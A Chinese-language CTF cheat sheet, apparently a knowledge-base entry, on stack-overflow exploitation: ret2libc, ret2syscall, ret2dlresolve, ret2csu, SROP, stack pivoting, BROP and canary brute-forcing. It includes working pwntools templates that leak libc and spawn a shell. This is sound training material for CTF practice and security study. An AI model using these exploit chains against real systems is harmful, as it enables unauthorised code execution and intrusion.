---
title: CTF Pwn - Stack ROP 与 Ret2* 利用
categories:
  - pwn
topics:
  - stack overflow
  - ROP
  - ret2libc
  - ret2csu
  - SROP
  - stack pivot
signals:
  - ret2libc
  - ret2csu
  - ret2syscall
  - ret2dlresolve
  - srop
  - brop
  - stack pivot
  - one_gadget
  - canary
load_when: Pwn 题存在栈溢出、可控返回地址或 canary/NX/PIE/RELRO 限制，需要构造 ROP、ret2* 或栈迁移链。
---

# CTF Pwn - Stack ROP 与 Ret2* 利用

> **适用版本**: glibc 2.27–2.42, pwntools 4.x, gdb + pwndbg, ROPgadget/ropper
> **最后更新**: 2026-11-28
> **覆盖**: ret2text/ret2libc/ret2plt/ret2syscall/ret2dlresolve/ret2csu/SROP/BROP/stack pivot
> **参考**: ir0nstone pwn notes, pwntools docs, ctf-wiki, picoCTF Solutions

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [栈帧与覆盖偏移](#栈帧与覆盖偏移)
  - [保护机制与可利用性](#保护机制与可利用性)
  - [调用约定与 gadget](#调用约定与-gadget)
  - [libc 泄露与版本确认](#libc-泄露与版本确认)
- [攻击链与解题流程](#攻击链与解题流程)
  - [Step 1：信息收集](#step-1信息收集)
  - [Step 2：确定偏移与泄露原语](#step-2确定偏移与泄露原语)
  - [Step 3：选择链的类型](#step-3选择链的类型)
  - [Step 4：构造与调试](#step-4构造与调试)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

栈题的第一信号是：程序把 `read`/`gets`/`scanf` 的结果写进一个明显小于输入长度的栈缓冲区，随后函数返回。典型入口是 `main` 里一个 `vuln()`，`char buf[0x20]` 却 `read(0, buf, 0x200)`。

五分钟内要做完的事：

1. `file ./chall` + `checksec --file=./chall`，确认 32/64 位、静态/动态、保护组合。
2. `./chall` 跑一遍，观察输入点数量、是否有回显、是否有 `fork` 行为（多轮交互通常意味着可以爆破 canary）。
3. 用 `cyclic` 定位偏移，确认覆盖到 `saved rip` 需要多少字节。
4. 列出可用原语：有没有 `puts`/`write`/`printf` 泄露、有没有 win 函数、有没有 `syscall; ret`、有没有可写且地址已知的段（`.bss`）。
5. 对照下表的保护组合选路线，不要一上来就写 `system("/bin/sh")`。

| 观察到的情况 | 优先路线 |
|--------------|----------|
| 有 win/后门函数，无 PIE | 直接覆盖返回地址到函数，注意栈对齐 |
| 动态链接 + 可泄露 GOT | ret2libc：泄 libc → 回 main/再触发 → system |
| 动态链接 + 已导入 system/execve 且有可控参数 | ret2plt |
| 静态链接，或 NX 关闭 | ret2syscall，必要时 mprotect + shellcode |
| Partial/No RELRO，无 libc、无 system | ret2dlresolve |
| 缺少 `pop rdx`/`pop rsi` 等 gadget | ret2csu 拼接 |
| 极小 gadget 集（只有 `syscall; ret`）或需要伪造完整上下文 | SROP |
| 溢出长度不够放下整条链 | stack pivot 到 `.bss`/堆，先 read 二次载荷 |
| 无任何泄露输出（blind） | BROP 或盲 ret2dlresolve |
| 有 canary 且 fork 多次 | 逐字节爆破 canary，再走 ret2libc |

## 核心知识点

### 栈帧与覆盖偏移

x86-64 的典型栈帧（向低地址生长）：

```text
高地址
+------------------+
| 调用者的栈        |
+------------------+
| 返回地址 (ret)    |  ← 覆盖目标
+------------------+
| saved rbp         |  ← 8 字节
+------------------+
| canary (fs:0x28)  |  ← 8 字节，最低字节固定为 0x00
+------------------+
| 局部变量 buf[N]   |  ← 溢出起点
+------------------+
低地址
```

偏移计算：

```bash
python3 -c "from pwn import *; print(cyclic(200))" | ./chall
# 崩溃后看 $rip / core，或直接
python3 -c "from pwn import *; print(cyclic_find(0x6161616c))"
```

在 pwndbg 里用 `cyclic -l 0x6161616c` 更快。注意 32 位下 `saved ebp` 只有 4 字节，偏移公式不同。

### 保护机制与可利用性

| 保护 | 检查项 | 阻止什么 | 常见绕过 |
|------|--------|----------|----------|
| NX | `NX enabled` | 栈上执行 shellcode | ROP/ret2libc；`mprotect` 后跳 shellcode |
| Canary | `Canary found` | 直接覆盖返回地址 | 泄露（格式化字符串/`puts` 越界）、fork 爆破、覆写 `__stack_chk_fail` GOT（旧 glibc/Partial RELRO） |
| PIE | `PIE enabled` | 硬编码代码地址 | 泄露代码指针；部分覆写低 1–2 字节；爆破 12 bit |
| RELRO | `Full RELRO` | 写 GOT | 改返回地址、`__exit_funcs`/`_IO_2_1_stdout_`（FSOP）、`__free_hook`（glibc < 2.34） |
| ASLR | 系统级 | 固定 libc/栈地址 | 泄露；32 位 libc 爆破 8–12 bit |
| FORTIFY | `FORTIFY` | 部分危险函数 | 换用未检查函数或走链 |

`Partial RELRO` 只读 `.got.plt` 之前的 GOT，`.got.plt` 仍可写，是最舒服的状态；`Full RELRO` 下 GOT 全只读，必须转向返回地址或 libc 内部结构。

### 调用约定与 gadget

- x86（cdecl）：参数从右到左压栈，调用者清理栈；`ret` 后紧跟返回地址，再往后是参数。
- x86-64（System V）：`rdi, rsi, rdx, rcx, r8, r9`，多出的参数走栈；调用前栈必须 16 字节对齐。
- 常见 gadget：`pop rdi; ret`、`pop rsi; pop r15; ret`、`pop rdx; ret`、`leave; ret`、`syscall; ret`、`add rsp, 0x...; ret`。
- 找 gadget：

```bash
ROPgadget --binary ./chall --only "pop|ret|syscall" | grep -E "pop rdi|pop rsi|pop rdx|syscall"
ropper --file ./chall --search "pop rdi"
```

- `ret2csu` 依赖 `__libc_csu_init` 的两段万能 gadget：第一段弹出 `rbx/rbp/r12/r13/r14/r15`，第二段把 `r14→rdx, r13→rsi, r12d→edi` 并 `call [r15+rbx*8]`。使用时令 `rbx=0, rbp=1`，把函数指针放在 `[r15]` 指向的内存（`.bss` 或 `__init_array`），调用后还要回收 `add rsp, 8` 与六个寄存器。

栈对齐规则：System V ABI 要求 `call` 前 `rsp % 16 == 0`，因此被调函数入口处 `rsp % 16 == 8`。ROP 链里每个 gadget 的 `pop`/`ret` 都会改变 `rsp`，链走到 `system` 时若入口对齐不对，glibc 内部的 `movaps` 会直接 `SIGSEGV`。经验判据：从溢出点起算，若链首是偶数个 8 字节 gadget 造成错位，插一个单独的 `ret` gadget 即可；不要凭感觉反复试，用 `gdb` 在 `system` 入口看 `p $rsp % 16`。

32 位泄露示例（参数在栈上，顺序与 x64 不同）：

```python
payload = flat(b'A'*off, elf.plt['puts'], elf.symbols['main'], elf.got['puts'])
# puts 返回后回到 main；栈上是"返回地址 → 参数"
leak = u32(io.recv(4))
libc.address = leak - libc.symbols['puts']
payload2 = flat(b'A'*off, libc.symbols['system'], 0xdeadbeef, next(libc.search(b'/bin/sh')))
```

`0xdeadbeef` 是 `system` 的伪返回地址（`system` 正常不会返回，占位即可）。

### libc 泄露与版本确认

最常见泄露：

```python
payload = flat(b'A'*offset, elf.plt['puts'], elf.symbols['main'], elf.got['puts'])
io.sendlineafter(b'> ', payload)
leak = u64(io.recvline().strip().ljust(8, b'\x00'))
libc.address = leak - libc.symbols['puts']
```

- `puts` 遇到 `\x00` 截断，泄露地址末尾有零字节时用 `write(1, got, 8)` 或 `printf("%s")`。
- 拿到泄露后到 [libc.rip](https://libc.rip/) 或 libc-database 查版本；也可用泄露符号的末 12 bit 反查。
- 本地与远程 libc 不一致时，用题目给的 `libc.so.6` + `patchelf --set-interpreter` / `LD_PRELOAD`，或 pwntools `ELF('./libc.so.6')`。
- `one_gadget libc.so.6` 给的是"满足约束即可 execve"的地址；约束常涉及 `[rsp+0x...] == NULL` 或 `rbp` 值，不满足就退回 `system("/bin/sh")` 链。
- `one_gadget` 的三大常见约束与处理：`[rsp+0x...] == NULL`（用 pivot 把栈指到零页，或先 `read` 一段全零到可控区）、`rbp == NULL`（链首插 `pop rbp; ret` 并填 0）、`[rbp-0x...] 可写`（把 `rbp` 指向 `.bss`）。`one_gadget --raw` 输出可直接拼进 `flat()`，但约束仍要自己验证。

## 攻击链与解题流程

### Step 1：信息收集

```bash
file ./chall; checksec --file=./chall
readelf -h ./chall | grep Type          # EXEC 还是 DYN
readelf -r ./chall | head               # RELRO 相关重定位
objdump -d ./chall | grep -E "@plt|syscall" | head -40
strings -a ./chall | grep -iE "flag|/bin/sh|system"
```

关注三件事：`Type` 是否为 `DYN`（PIE）、`@plt` 里有哪些函数、是否存在 `syscall` 指令。

### Step 2：确定偏移与泄露原语

- 溢出点到返回地址的偏移用 cyclic 精确定位；若程序在 `read` 后又调用了别的函数，冲突点可能不是返回地址而是某个回调指针，需要看反汇编。
- 泄露原语优先级：`write@plt` > `puts@plt` > `printf` > 格式化字符串。`write` 不截断，最稳。
- 若程序只允许一次输入，用"泄露 + 返回 main"制造第二次机会；`main` 地址可从符号或反汇编取得（PIE 下用泄露的代码地址加偏移）。

### Step 3：选择链的类型

按"有没有泄露、是不是静态、RELRO 等级、缓冲区大小"四问选：

1. **有 win 函数**：`flat(b'A'*off, win)`；x64 下若 `win` 内部有 `movaps`，先加一个 `ret` gadget 对齐。
2. **有 libc 泄露**：ret2libc。`rop = ROP([elf, libc]); rop.call('system', [binsh])`，或手写 `pop rdi; ret + binsh + system`。
3. **无 libc 但导入了 system**：ret2plt，参数用 `pop rdi; ret` 传。
4. **静态链接**：ret2syscall。找 `pop rax; ret`（或 `mov eax, 0x3b; ret` 类序列）+ `pop rdi; ret` + `pop rsi; ret` + `pop rdx; ret` + `syscall; ret`，布置 `execve("/bin/sh", 0, 0)`；没有完整 gadget 时用 `mprotect` 把 `.bss` 改成可执行再跳 shellcode。
5. **Partial/No RELRO、无 libc**：ret2dlresolve。pwntools 直接给假结构：

```python
dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
rop = ROP(elf)
rop.read(0, dlresolve.data_addr)
rop.ret2dlresolve(dlresolve)
io.send(flat({off: rop.chain()}))
io.sendline(dlresolve.payload)
```

6. **缺 `pop rdx`/`pop rsi`**：ret2csu 补 `rdx/rsi/edi`，再 `call` 目标。
7. **gadget 极少**：SROP。需要 `syscall; ret`，把 `rax` 置 15，触发 `rt_sigreturn`，用伪造的 `sigframe` 一次性设置 `rip=syscall; rax=59; rdi=binsh; rsp=...`。
8. **空间不够**：pivot。`pop rbp; ret` 设 `rbp = pivot-8`，再 `leave; ret`；或用 `xchg rsp, rax; ret`。先 `read(0, bss, 0x400)` 把长链写到 `.bss`，再迁过去。
9. **盲打**：BROP。先找 stop gadget（正常返回而非崩溃），再扫 PLT、找 `write`/`puts` 泄露，最后 ret2dlresolve 或直接 syscall。BROP 的四步是：① 用 stop gadget 校准"崩溃/不崩溃"信号；② 扫 `0x400000` 起的 PLT 区间，找到能调用 `write(1, got, n)` 的 plt 项；③ 用 `pop rdi/rsi/rdx` 或 ret2csu 布置参数，泄露内存；④ 拿到 libc/代码后回到常规链。

### Step 4：构造与调试

```python
from pwn import *
context.binary = elf = ELF('./chall')
libc = ELF('./libc.so.6')
io = process('./chall')          # remote('host', port)

rop = ROP(elf)
rop.puts(elf.got['puts'])
rop.call(elf.symbols['main'])
io.sendlineafter(b'> ', flat({0x28: rop.chain()}))
leak = u64(io.recvline().strip().ljust(8, b'\x00'))
libc.address = leak - libc.symbols['puts']

rop2 = ROP([elf, libc])
rop2.system(next(libc.search(b'/bin/sh')))
io.sendlineafter(b'> ', flat({0x28: rop2.chain()}))
io.interactive()
```

调试要点：`gdb.attach(io)` 后在 `ret` 处下断点，看 `telescope $rsp 16` 是否按预期排布；链错位时优先怀疑偏移、对齐和 `recvuntil` 的消费量。

## 常见变体与绕过

- **Canary 泄露**：函数内部有 `printf(buf)`/`puts(buf)` 且缓冲区未初始化时，直接读栈上的 canary；或用 `%p` 格式化字符串定位。x64 canary 最低字节为 `\x00`，`puts` 截断后通常只能泄露 7 字节，末尾补 `\x00` 即可。
- **Canary 爆破**：程序 `fork` 后子进程共享 canary。逐字节尝试，正确时程序继续运行，错误时崩溃且父进程不受影响；每字节最多 256 次，7 字节约 1–2 千次交互，配合 `pwntools` 循环即可。
- **PIE 部分覆写**：返回地址低 12 bit 在页内不变，只覆写 1–2 字节即可跳到同页的 `win`/gadget；成功率约 1/16（覆写 1.5 字节时）。
- **Full RELRO**：GOT 不可写时，改返回地址、`__exit_funcs`（`exit` 时调用）、`_IO_2_1_stdout_`/`_IO_list_all`（FSOP），或 glibc < 2.34 的 `__free_hook`/`__malloc_hook`。FSOP 细节见 `knowledge/pwn-heap-glibc.md`。
- **静态二进制**：没有 libc 符号，走 syscall；若连 `pop rax` 都没有，用 `ret2csu` 或 SROP，或找 `mov eax, imm; ret` 的片段。
- **32 位差异**：参数在栈上，`ret` 后直接排参数；libc 基址随机化只有 8–12 bit，可爆破；`int 0x80` 与 `sysenter` 都要准备。
- **无换行/有换行限制**：`gets` 保留换行、`read` 不补零；payload 里出现 `\n` 会截断时改用 `send` 并精确控制长度。
- **栈迁移的两种写法**：`leave; ret` 需要先把 `rbp` 设为 `pivot-8`（`pop rbp; ret`），否则 `ret` 会跳过 chain 前 8 字节；`xchg rsp, rax` 需要 `rax` 指向可控缓冲区。
- **seccomp 拦截 execve**：改用 ORW 链（open/read/write）或 `sendfile`，见 `knowledge/pwn-shellcode-seccomp.md`。

## 工具与脚本模板

```bash
# 保护与符号
checksec --file=./chall
readelf -s ./chall | grep -E "FUNC.*(main|win|system)"
# gadget
ROPgadget --binary ./chall --depth 8 > gadgets.txt
grep -E "pop rdi ; ret|pop rsi ; pop|pop rdx ; ret|syscall" gadgets.txt
# 调试
gdb -q ./chall -ex "b *main" -ex "run"
# libc 查版本
one_gadget ./libc.so.6
# 本地复现远程 libc
patchelf --set-interpreter ./ld-linux-x86-64.so.2 --set-rpath . ./chall
```

pwndbg 常用：`telescope $rsp 20`、`vmmap`、`got`、`stack 40`、`search -t string "/bin/sh"`、`cyclic -l <addr>`、`rop --grep "pop rdi"`。

通用交互骨架：

```python
def sl(a): io.sendlineafter(b'> ', a)
def ru(a): return io.recvuntil(a)
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|------|------|------|
| 本地打通、远程 EOF | libc/内核版本不同 | 用题目 libc + 正确 ld；核对 `puts` 偏移 |
| `system` 崩溃在 `movaps` | x64 栈未 16 字节对齐 | 在 `system` 前加一个 `ret` |
| 泄露值明显不对 | `puts` 截断或读到了错误 GOT | 换 `write(1, got, 8)`；核对 GOT 项 |
| 链只执行一半 | 偏移错 8 字节 / `pop` 顺序错 | 用 `telescope` 对照栈；逐 gadget 单步 |
| canary 爆破总在最后一字节失败 | 覆盖了 canary 的 `\x00` | 最后一字节直接发 `\x00`，不要"猜" |
| `one_gadget` 不生效 | 约束不满足 | 换 gadget 或改走 `system` 链 |
| 远程交互卡住 | `recvuntil` 吃掉了泄露 | 用 `recvline`/固定长度读取 |

验证顺序：本地 `process` → 同 libc 的本地 loader → 远程。每步都保留原始交互日志，便于定位是偏移、泄露还是链的问题。

## 进阶方向

- ROP Emporium（ret2csu/pivot/fluff 分项训练）、pwn.college 的 memory corruption 模块。
- 堆利用转向 `knowledge/pwn-heap-glibc.md`；沙箱与 ORW 转向 `knowledge/pwn-shellcode-seccomp.md`；内核题转向 `knowledge/kernel-pwn.md`。
- 多架构（AArch64/MIPS）与静态 Go/Rust 二进制见 `knowledge/pwn-arch-platform.md`。
- 练习顺序：ret2text → ret2libc → ret2csu → ret2dlresolve → SROP → pivot/BROP。

## 参考来源

- [ir0nstone pwn notes](https://ir0nstone.gitbook.io/notes/) — 访问于 2026-11-28
- [pwntools ROP documentation](https://docs.pwntools.com/en/stable/rop/rop.html) — 访问于 2026-11-28
- [pwntools Ret2dlresolvePayload](https://docs.pwntools.com/en/stable/rop/ret2dlresolve.html) — 访问于 2026-11-28
- [ctf-wiki 栈溢出基础](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/stackoverflow-basic/) — 访问于 2026-11-28
- [picoCTF Solutions: ROP Beyond ret2libc](https://picoctfsolutions.com/posts/rop-chain-without-libc) — 访问于 2026-11-28
- [Hacking Blind: Blind Return-Oriented Programming (IEEE S&P 2014)](https://www.ieee-security.org/TC/SP2014/papers/HackingBlind.pdf) — 访问于 2026-11-28
- [Framing Signals: Sigreturn-Oriented Programming (IEEE S&P 2014)](https://www.ieee-security.org/TC/SP2014/papers/FramingSignals-AReturntoPortableShellcode.pdf) — 访问于 2026-11-28
- [one_gadget](https://github.com/david942j/one_gadget) — 访问于 2026-11-28
- [pwndbg documentation](https://pwndbg.re/) — 访问于 2026-11-28
- [libc-database](https://github.com/niklasb/libc-database) — 访问于 2026-11-28
